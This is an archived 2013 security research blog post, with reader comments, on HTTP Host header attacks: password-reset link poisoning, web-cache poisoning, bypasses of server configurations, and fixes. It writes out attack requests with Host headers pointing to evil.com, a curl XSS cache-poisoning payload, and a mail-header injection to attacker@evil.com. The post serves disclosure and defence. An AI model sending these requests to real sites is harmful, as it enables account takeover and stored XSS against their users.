# Practical HTTP Host header attacks - the password reset request and the link the mail carries

source: http://www.skeletonscribe.net/2013/05/practical-http-host-header-attacks.html
author: James Kettle, published 2013-05-01, fetched 2026-12-10.
what it prints: the password-reset request with the host header set, and the link the delivered mail carried afterwards.
redactions: two values the page printed are marked in place, the form CSRF token and the reset key, per the register's
rule that a credential string is never reproduced. The sentences around them stay readable and the requests are intact.

---

[1] Skeleton Scribe: Practical HTTP Host header attacks — skeletonscribe.net (2013-05-01)
http://www.skeletonscribe.net/2013/05/practical-http-host-header-attacks.html

Skeleton Scribe: Practical HTTP Host header attacks

## Wednesday, 1 May 2013

### Password reset and web-cache poisoning

#### (And a little surprise in RFC-2616)

2020 update: I've designed an up to date and in-depth exploration of this topic with interactive labs, which you can find at HTTP Host header attacks. The original post is preserved below:

### Introduction

 How does a deployable web-application know where it is? Creating a trustworthy absolute URI is trickier than it sounds. Developers often resort to the exceedingly untrustworthy HTTP Host header (_SERVER["HTTP_HOST"] in PHP). Even otherwise-secure applications trust this value enough to write it to the page without HTML-encoding it with code equivalent to: (Django, Gallery, others) ....and even directly import scripts from it: (Various) There are two main ways to exploit this trust in regular web applications. The first approach is web-cache poisoning; manipulating caching systems into storing a page generated with a malicious Host and serving it to others. The second technique abuses alternative channels like password reset emails where the poisoned content is delivered directly to the target. In this post I'll look at how to exploit each of these in the presence of 'secured' server configurations, and how to successfully secure applications and servers.

### Password reset poisoning

 Popular photo-album platform Gallery uses a common approach to forgotten password functionality. When a user requests a password reset it generates a (now) random key:

 Places it in a link to the site:

 and emails to the address on record for that user. [Full code] When the user visits the link, the presence of the key proves that they can read content sent to the email address, and thus must be the rightful owner of the account. The vulnerability was that url::abs_site used the Host header provided by the person requesting the reset, so an attacker could trigger password reset emails poisoned with a hijacked link by tampering with their Host header:

> > POST /password/reset HTTP/1.1 > Host: evil.com > ... > csrf=[redacted: the form CSRF token as the 2013 page printed it]&name=admin

 ![](https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEg2JVvynQfGmRZugtu-IBQ2h1hBw8Q_77pDO_MVAlNICVkU3YyuzD0fVTBm4fNghPUPiDyOj0KFaZFjf07k3XHGRsIJ65z-IP6QVRMPg3-115KprNX09hzK7deXhkzO0tpUKzqxQ4F8JOkY/s640/gallery_email.png) This technique also worked on Django, Piwik and Joomla, and still works on a few other major applications, frameworks and libraries that I can't name due to an unfortunate series of mistakes on my part. Of course, this attack will fail unless the target clicks the poisoned link in the unexpected password reset email. There are some techniques for encouraging this click but I'll leave those to your imagination. In other cases, the Host may be URL-decoded and placed directly into the email header allowing mail header injection. Using this, attackers can easily hijack accounts by BCCing password reset emails to themselves - Mozilla Persona had an issue somewhat like this, back in alpha. Even if the application's mailer ignores attempts to BCC other email addresses directly, it's often possible to bounce the email to another address by injecting \r\nReturn-To: attacker@evil.com followed by an attachment engineered to trigger a bounce, like a zip bomb.

### Cache poisoning

 Web-cache poisoning using the Host header was first raised as a potential attack vector by Carlos Beuno in 2008. 5 years later there's no shortage of sites implicitly trusting the host header so I'll focus on the practicalities of poisoning caches. Such attacks are often difficult as all modern standalone caches are Host-aware; they will never assume that the following two requests reference the same resource: > GET /index.html HTTP/1.1 > GET /index.html HTTP/1.1 > Host: example.com > Host: evil.com So, to persuade a cache to serve our poisoned response to someone else we need to create a disconnect between the host header the cache sees, and the host header the application sees. In the case of the popular caching solution Varnish, this can be achieved using duplicate Host headers. Varnish uses the first host header it sees to identify the request, but Apache concatenates all host headers present and Nginx uses the last host header [1]. This means that you can poison a Varnish cache with URLs pointing at evil.com by making the following request:

> > GET / HTTP/1.1 > Host: example.com > Host: evil.com

 Application-level caches can also be susceptible. Joomla writes the Host header to every page without HTML-encoding it, and its cache is entirely oblivious to the Host header. Gaining persistent XSS on the homepage of a Joomla installation was as easy as:

> curl -H "Host: cow\"onerror='alert(1)'rel='stylesheet'" http://example.com/ | fgrep cow\"

```
This will create the following request:
```

> > GET / HTTP/1.1 > Host: cow"onerror='alert(1)'rel='stylesheet'

 The response should show a poisoned element:

> <link href="http://cow"onerror='alert(1)'rel='stylesheet'/" rel="canonical"/>

To verify that the cache has been poisoned, just load the homepage in a browser and observe the popup.

### 'Secured' configurations

 So far I've assumed that you can make a HTTP request with an arbitrary Host header arrive at any application. Given that the intended purpose of the Host header is to ensure that a request is passed to the correct application at a given IP address, it's not always that simple. Sometimes it is trivial. If Apache receives an unrecognized Host header, it passes it to the first virtual host defined in httpd.conf. As such, it's possible to pass requests with arbitrary host headers directly to a sizable number of applications. Django was aware of this default-vhost risk and responded by advising that users create a dummy default-vhost to act as a catchall for requests with unexpected Host headers, ensuring that Django applications never got passed requests with unexpected Host headers. The first bypass for this used X-Forwarded-For's friend, the X-Forwarded-Host header, which effectively overrode the Host header. Django was aware of the cache-poisoning risk and fixed this issue in September 2011 by disabling support for the X-Forwarded-Host header by default. Mozilla neglected to update addons.mozilla.org, which I discovered in April 2012 with the following request:

> > POST /en-US/firefox/user/pwreset HTTP/1.1> Host: addons.mozilla.org > X-Forwarded-Host: evil.com

 Even patched Django installations were still vulnerable to attack. Webservers allow a port to be specified in the Host header, but ignore it for the purpose of deciding which virtual host to pass the request to. This is simple to exploit using the ever-useful http://username:password@domain.com syntax:

> > POST /en-US/firefox/user/pwreset HTTP/1.1> Host: addons.mozilla.org:@passwordreset.net

 This resulted in the following (admittedly suspicious) password reset link: https://addons.mozilla.org:@passwordreset.net/users/pwreset/[redacted: the reset key as the 2013 page printed it] If you click it, you'll notice that your browser sends the key to passwordreset.net before creating the suspicious URL popup. Django released a patch for this issue shortly after I reported it: https://www.djangoproject.com/weblog/2012/oct/17/security/

 Unfortunately, Django's patch simply used a blacklist to filter @ and a few other characters. As the password reset email is sent in plaintext rather than HTML, a space breaks the URL into two separate links:

> > POST /en-US/firefox/users/pwreset HTTP/1.1 > Host: addons.mozilla.org: www.securepasswordreset.com

Django's followup patch ensured that the port specification in the Host header could only contain numbers, preventing the port-based attack entirely. However, the arguably ultimate authority on virtual hosting, RFC2616, has the following to say:

> 5.2 The Resource Identified by a Request [...] If Request-URI is an absoluteURI, the host is part of the Request-URI. Any Host header field value in the request MUST be ignored.

 The result? On Apache and Nginx (and all compliant servers) it's possible to route requests with arbitrary host headers to any application present by using an absolute URI:

> > POST https://addons.mozilla.org/en-US/firefox/users/pwreset HTTP/1.1 > Host: evil.com

 This request results in a SERVER_NAME of addons.mozilla.org but a HTTP['HOST'] of evil.com. Applications that use SERVER_NAME rather than HTTP['HOST'] are unaffected by this particular trick, but can still be exploited on common server configurations. See HTTP_HOST vs. SERVER_NAME for more information of the difference between these two variables. Django fixed this in February 2013 by enforcing a whitelist of allowed hosts. See the documentation for more details. However, these attack techniques still work fine on many other web applications.

### Securing servers

 Due to the aforementioned absolute request URI technique, making the Host header itself trustworthy is almost a lost cause. What you can do is make SERVER_NAME trustworthy. This can be achieved under Apache (instructions) and Nginx (instructions) by creating a dummy vhost that catches all requests with unrecognized Host headers. It can also be done under Nginx by specifying a non-wildcard SERVER_NAME, and under Apache by using a non-wildcard serverName and turning the UseCanonicalName directive on. I'd recommend using both approaches wherever possible. A patch for Varnish should be released shortly. As a workaround until then, you can add the following to the config file: import std; sub vcl_recv { std.collect(req.http.host); }

### Securing applications

 Fixing this issue is difficult, as there is no entirely automatic way to identify which host names the administrator trusts. The safest, albeit mildly inconvenient solution, is to use Django's approach of requiring administrators to provide a whitelist of trusted domains during the initial site setup process. If that is too drastic, at least ensure that SERVER_NAME is used instead of the Host header, and encourage users to use a secure server configuration.

### Further research

- More effective / less inconvenient fixes
- Automated detection
- Exploiting wildcard whitelists with XSS & window.history
- Exploiting multipart password reset emails by predicting boundaries
- Better cache fuzzing (trailing Host headers?)

 Thanks to Mozilla for funding this research via their bug-bounty program, Varnish for the handy workaround, and the teams behind Django, Gallery, and Joomla for their speedy patches. If you're interested in automated detection of this issue, check out the ActiveScan++ plugin I made for Burp Suite. (Disclaimer: I work for PortSwigger). For a discussion of how this extension works, and a demo of web-cache poisoning against Typo3, see the following video from OWASP AppSec EU: ActiveScan++: Augmenting manual testing with attack proxy plugins. Feel free to drop a comment, email or DM me if you have any observations or queries.

 Posted by James Kettle at 00:09

#### 39 comments:

1. Sushil 2 May 2013 at 07:26

Brilliant post on how to exploit host header.

Reply Delete

Replies

Reply
2. Anonymous 2 May 2013 at 09:32

Manipulating the host header only works on dedicated servers, right? If you are hosted with multiple virtual hosts on the same machine, modifying the host header will prevent your post to be delivered to the correct web site?

Reply Delete

Replies

![](https://www.blogger.com/img/blogger_logo_round_35.png)

James Kettle 2 May 2013 at 19:38

Good question! Sometimes you can use an absolute URI to get your request delivered to the correct website. For example, take the shared host http://skeletonpocs.appspot.com/iframepreview If we set the correct Host, we get the content: >curl -v http://skeletonpocs.appspot.com/iframepreview > GET /iframepreview HTTP/1.1 > Host: skeletonpocs.appspot.com [snip] > HTTP/1.1 200 OK > ... > "Please carefully review the manifestos"... If we send an incorrect Host, we get a 404: > curl -H "Host: cow" -v http://skeletonpocs.appspot.com/iframepreview > GET /iframepreview HTTP/1.1 > Host: cow [snip] > HTTP/1.1 404 Not Found But if we send an correct absolute URI with an invalid host, we get the actual content. I'll use telnet for this because cURL doesn't support it... > telnet skeletonpocs.appspot.com 80 > GET http://skeletonpocs.appspot.com/iframepreview HTTP/1.1 > Host: cow [snip] > HTTP/1.1 200 OK > ... > "Please carefully review the manifestos"... However, this technique doesn't always work because using absolute URIs in request lines breaks applications like Joomla. Hope that makes sense now.

Delete

Replies

Reply

Reply
3. Anonymous 4 May 2013 at 08:39

This is beautiful and frightening. I never expected this to to be widely-exploitable in the wild, but multiple Host headers? Good job. -- Carlos Bueno

Reply Delete

Replies

Reply
4. Anonymous 3 June 2013 at 10:40

"Nginx uses the last host header" You're wrong. Nginx uses the first one.

Reply Delete

Replies

![](https://www.blogger.com/img/blogger_logo_round_35.png)

James Kettle 3 June 2013 at 18:33

I've just double checked this using PHP behind Nginx. In that configuration, HTTP_HOST is definitely set to the last host header. What setup are you using?

Delete

Replies

Reply

![](https://www.blogger.com/img/blogger_logo_round_35.png)

Unknown 27 February 2018 at 07:24

Dear sir/mam Can you provide a solution(in java ) for The web application should use the SERVER_NAME instead of the Host header. It is also recommended to create a dummy vhost that catches all requests with unrecognized Host headers.

Delete

Replies

Reply

Reply
5. Andy 14 December 2013 at 18:34

Thanks

Reply Delete

Replies

Reply
6. Tina 29 March 2014 at 11:15

Good one!

Reply Delete

Replies

Reply
7. dlabs 14 July 2014 at 04:48

Can u explain how a simple HTML site got attacked by this threat. And steps to avoid attacks in a non technical way

Reply Delete

Replies

![](https://www.blogger.com/img/blogger_logo_round_35.png)

James Kettle 14 July 2014 at 20:25

Websites that are purely static HTML are not vulnerable to this attack.

Delete

Replies

Reply

Anonymous 23 July 2014 at 14:36

Why wouldnt purely static HTML pages not be vulnerable to this attack?

Delete

Replies

Reply

![](https://www.blogger.com/img/blogger_logo_round_35.png)

Lars 22 June 2015 at 13:05

Because HTML is not processed by the server. It's processed in the browser of the user using the site.

Delete

Replies

Reply

Reply
8. Anonymous 27 October 2014 at 16:54

Is it possible to exploit it remotely or only from the network.

Reply Delete

Replies

![](https://www.blogger.com/img/blogger_logo_round_35.png)

James Kettle 27 October 2014 at 19:37

In most cases this is remotely exploitable - anyone who can access a vulnerable website can exploit it.

Delete

Replies

Reply

Pawan Dwivedee 20 December 2017 at 08:17

How would an attacker remotely exploit this and modify the host header of the user?

Delete

Replies

Reply

Reply
9. Anonymous 22 February 2015 at 19:41

does using https reolve the problem

Reply Delete

Replies

![](https://www.blogger.com/img/blogger_logo_round_35.png)

James Kettle 21 March 2015 at 12:06

No. HTTPS is only designed to prevent middleperson attacks.

Delete

Replies

Reply

Reply
10. ![](https://www.blogger.com/img/blogger_logo_round_35.png)

James Kettle 26 May 2015 at 21:54

Cache poisoning is a tricky attack to perform successfully, but it's easy to verify if it worked. Just request the resource you tried to poison the cache of. In this case, that would look like: GET / HTTP/1.1 Host: www.victimsite.com If you get a redirect to attackersite.com then the attack worked, otherwise it didn't.

Reply Delete

Replies

Reply
11. ![](https://www.blogger.com/img/blogger_logo_round_35.png)

ms 16 June 2015 at 07:33

Could you please tell the solution for "codeigniter" framework with apache server

Reply Delete

Replies

Reply
12. faisal 6 January 2016 at 12:21

how to prevent host header attack on IIS server,

Reply Delete

Replies

Reply
13. Anonymous 15 March 2016 at 07:28

How do I implement this on IIS 7.xxx

Reply Delete

Replies

Reply
14. ![](https://www.blogger.com/img/blogger_logo_round_35.png)

Unknown 16 March 2016 at 01:25

It gives 303 see other response and redirects :/ is it really vulnerable ??

Reply Delete

Replies

![](https://www.blogger.com/img/blogger_logo_round_35.png)

Nigel 18 August 2016 at 07:04

3 or 4 years down the line? Hopefully not. YMMV, of course.

Delete

Replies

Reply

Anonymous 19 May 2017 at 20:53

Dinesh, it might be. Some sites take a POST then redirect when they process the input. So it may work.

Delete

Replies

Reply

Reply
15. ![](https://www.blogger.com/img/blogger_logo_round_35.png)

agg 4 October 2016 at 15:43

Como hago para asp net y IIS.Ayuda por favor.

Reply Delete

Replies

Reply
16. ![](https://www.blogger.com/img/blogger_logo_round_35.png)

prax 24 April 2017 at 21:41

Do the steps mentioned under "Securing servers" work for Apache Tomcat servers that run java applications? Thanks

Reply Delete

Replies

Reply
17. ![](https://www.blogger.com/img/blogger_logo_round_35.png)

Unknown 18 June 2017 at 23:55

Why do you say Django's approach is "mildly inconvenient" if we are talking about only 2 or 3 lines of code at the start of the script? Keeping in mind that it will work everywhere. Not intended to contradict you, but I thought that was a really nice solution. And thank you really much for this article, It was very illustrative! :)

Reply Delete

Replies

![](https://www.blogger.com/img/blogger_logo_round_35.png)

James Kettle 21 August 2017 at 15:40

It's mildly inconvenient because every single user that installs Django has to do it, so it makes the setup process slightly less slick.

Delete

Replies

Reply

Reply
18. ![](https://www.blogger.com/img/blogger_logo_round_35.png)

Unknown 22 August 2017 at 13:44

Just awesome! Keep the good work!

Reply Delete

Replies

Reply
19. ![](https://www.blogger.com/img/blogger_logo_round_35.png)

Unknown 26 August 2017 at 16:00

Tested this in Go, And glad to say that it is implemented correctly, So if you give more than 1 Host headers, It'll pick the first one.

Reply Delete

Replies

Reply
20. Anonymous 15 September 2017 at 02:31

who know how to prevent 301 redirect when use curl -vLH 'Host: www.whitehatsec.com' http://home.com/guest/site-search-results.html?host_header=host

Reply Delete

Replies

Reply
21. Anonymous 23 October 2017 at 11:38

How would an attacker remotely exploit this and modify the host header of the user?

Reply Delete

Replies

Reply
22. ![](https://www.blogger.com/img/blogger_logo_round_35.png)

Olivia Orr 7 February 2018 at 17:31

What means if it gives 301 Moved Permanently Error?

Reply Delete

Replies

Reply
23. ![](https://www.blogger.com/img/blogger_logo_round_35.png)

ChrisGuerra 16 March 2018 at 15:00

Just awesome! Keep the good work!

Reply Delete

Replies

Reply
24. Anonymous 25 October 2018 at 10:22

How would an attacker remotely exploit this and modify the host header of the target user?

Reply Delete

Replies

![](https://www.blogger.com/img/blogger_logo_round_35.png)

James Kettle 23 August 2019 at 14:39

The attacker does not need to modify the host header of the target user. The attacker modifies their own host header when requesting a password reset.

Delete

Replies

Reply

Reply
25. ![](https://www.blogger.com/img/blogger_logo_round_35.png)

dsadasd 15 April 2019 at 00:53

Correct me if I’m wrong here James, but wouldn’t you be able to use a combination of host-header injection and response smuggling to steal information off the private network? GET / HTTP/1.1 or GET http://legit.host/ Host: evil.host or legit.host or combination of SSRF’s here through @, :@, %0a%0d CRLF Splitting etc + “Cracking up the Lens” techniques? So the idea here is to issue a single request to the server (where in fact the proxy would split these into two where the second would point to the resource residing on a private network (accessible only from the proxy - could be for example a content server in corporate architectures) the second request could be prefixed with transfer-encodinng chunking and caching the private content on publicly available page?

Reply Delete

Replies

![](https://www.blogger.com/img/blogger_logo_round_35.png)

James Kettle 23 August 2019 at 14:42

I'm not 100% sure what you mean, but I do something like that against New Relic in my recently published HTTP Request Smuggling research: https://portswigger.net/blog/http-desync-attacks-request-smuggling-reborn

Delete

Replies

Reply

Reply
